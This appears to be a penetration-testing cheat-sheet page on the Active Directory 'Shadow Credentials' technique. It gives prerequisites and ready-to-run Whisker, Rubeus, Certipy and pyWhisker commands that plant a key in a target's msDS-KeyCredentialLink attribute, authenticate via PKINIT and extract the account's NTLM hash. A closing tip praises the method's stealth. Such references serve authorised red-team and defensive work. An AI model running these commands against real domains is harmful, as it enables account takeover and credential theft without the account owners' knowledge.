# Shadow Credentials (`msDS-KeyCredentialLink`)

Write an attacker-generated X.509 public key into a target user or computer's `msDS-KeyCredentialLink` attribute, then authenticate via **PKINIT** as that account and recover its NTLM hash via **UnPAC-the-Hash**—without changing the target's password.

---

## Prerequisites
- `GenericAll`, `GenericWrite`, or `WriteProperty` (`msDS-KeyCredentialLink`) on the target User or Computer.
- Domain Functional Level ≥ Windows Server 2016 and **AD CS** deployed (so DCs have a Kerberos Authentication certificate for PKINIT).

---

## Exploitation

{% tabs %}
{% tab title="Windows (Whisker + Rubeus)" %}
```cmd
# 1. Add KeyCredential to target (generates .pfx + outputs Rubeus command)
Whisker.exe add /target:<TARGET_USER_OR_COMPUTER> /domain:<DOMAIN> /dc:<DC>

# 2. Request TGT + UnPAC-the-Hash
Rubeus.exe asktgt /user:<TARGET_USER_OR_COMPUTER> /certificate:<BASE64_OR_PFX> /password:<PFX_PASS> /domain:<DOMAIN> /dc:<DC> /getcredentials /show /ptt

# 3. Cleanup after testing
Whisker.exe remove /target:<TARGET_USER_OR_COMPUTER> /DeviceID:<GUID>
```
{% endtab %}
{% tab title="Linux (Certipy / pyWhisker)" %}
```bash
# Certipy auto-adds KeyCredential, authenticates via PKINIT, extracts NT hash, and optionally cleans up
certipy shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -account '<TARGET_USER_OR_COMPUTER>'

# Or step-by-step with pywhisker:
pywhisker -d <DOMAIN> -u '<USER>' -p '<PASSWORD>' --dc-ip <DC_IP> -t '<TARGET_USER_OR_COMPUTER>' -a add
certipy auth -pfx <OUTPUT.pfx> -dc-ip <DC_IP>
```
{% endtab %}
{% endtabs %}

{% hint style="success" %}
**Stealth Advantage:** Unlike `ForceChangePassword`, Shadow Credentials never lock out or disrupt the legitimate user's session or password.
{% endhint %}

